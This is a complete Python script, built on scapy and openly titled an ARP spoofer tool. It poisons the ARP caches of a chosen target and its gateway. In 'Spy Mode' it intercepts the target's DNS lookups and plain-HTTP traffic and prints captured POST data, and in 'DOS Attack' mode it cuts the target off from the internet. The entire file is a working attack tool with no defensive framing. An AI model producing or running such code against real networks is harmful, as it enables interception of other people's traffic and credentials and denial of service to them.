import scapy.all as scapy
from scapy.layers.http import HTTPRequest
import time
import sys
import threading
import subprocess

def set_ip_forwarding(value):
    command = f"sysctl -w net.inet.ip.forwarding={value}"
    try:
        subprocess.run(command, shell=True, check=True, stdout=subprocess.DEVNULL)
        state = "ENABLED" if value == 1 else "DISABLED"
        print(f"[*] IP Forwarding {state}")
    except Exception as e:
        print(f"[!] Failed to change IP Forwarding: {e}")

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    try:
        answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False, iface='en0')[0]
        if answered_list:
            return answered_list[0][1].hwsrc
    except Exception as e:
        pass
    return None

def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    if not target_mac:
        return False
    packet = scapy.Ether(dst=target_mac) / scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.sendp(packet, verbose=False, iface='en0')
    return True

def restore(dest_ip, source_ip):
    dest_mac = get_mac(dest_ip)
    source_mac = get_mac(source_ip)
    if dest_mac and source_mac:
        packet = scapy.Ether(dst=dest_mac) / scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip,
                                                       hwsrc=source_mac)
        scapy.sendp(packet, count=4, verbose=False, iface='en0')

visited_domains = {}

def process_packet(packet):
    if packet.haslayer(scapy.DNSQR):
        try:
            url = packet[scapy.DNSQR].qname.decode('utf-8')
            current_time = time.time()
            if url in visited_domains and (current_time - visited_domains[url] < 5):
                return
            visited_domains[url] = current_time
            print(f"\n[DNS] User looked for: {url}")
        except:
            pass
    elif packet.haslayer(HTTPRequest):
        try:
            host = packet[HTTPRequest].Host.decode('utf-8')
            path = packet[HTTPRequest].Path.decode('utf-8')
            full_url = f"{host}{path}"
            print(f"\n[HTTP-DANGER] User visiting INSECURE site: {full_url}")
            if packet.haslayer(scapy.Raw):
                load = packet[scapy.Raw].load.decode('utf-8', errors='ignore')
                if packet[HTTPRequest].Method.decode() == "POST":
                    print(f"   [+] DATA INTERCEPTED: {load}")
        except:
            pass

def start_sniffer():
    scapy.sniff(filter="udp port 53 or tcp port 80", prn=process_packet, store=0, iface='en0')

def get_user_input():
    print("\n--- ARP SPOOFER TOOL (TURBO MODE) ---")
    target_ip = input("Enter Target IP: ")
    gateway_ip = input("Enter Gateway IP: ")
    print("\nSelect Mode:")
    print("1. MITM + Smart Sniffer (Spy Mode)")
    print("2. DOS Attack (Disconnect Mode)")
    while True:
        choice = input("Choice (1/2): ")
        if choice in ['1', '2']:
            return target_ip, gateway_ip, choice
        print("Invalid choice. Please enter 1 or 2.")

if __name__ == "__main__":
    target_ip, gateway_ip, mode = get_user_input()
    try:
        print(f"\n[*] Starting Attack on {target_ip}...")
        if mode == '1':
            set_ip_forwarding(1)
            sniffer_thread = threading.Thread(target=start_sniffer, daemon=True)
            sniffer_thread.start()
            print("[*] Smart Sniffer started (DNS + HTTP).")
        elif mode == '2':
            set_ip_forwarding(0)
            print("[*] DOS Mode active. Target internet blocked.")
        packet_count = 0
        while True:
            sent1 = spoof(target_ip, gateway_ip)
            sent2 = spoof(gateway_ip, target_ip)
            if sent1 and sent2:
                packet_count += 2
                sys.stdout.write(f"\r[+] Packets Sent: {packet_count}")
                sys.stdout.flush()
            else:
                sys.stdout.write(f"\r[!] Target/Gateway not reachable. Retrying...")
                sys.stdout.flush()
            time.sleep(0.1)

    except KeyboardInterrupt:
        print("\n\n[!] Detected Ctrl+C. Cleaning up...")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("[*] ARP tables restored.")
        set_ip_forwarding(0)
        print("[*] Cleanup complete. Exiting.")
        sys.exit(0)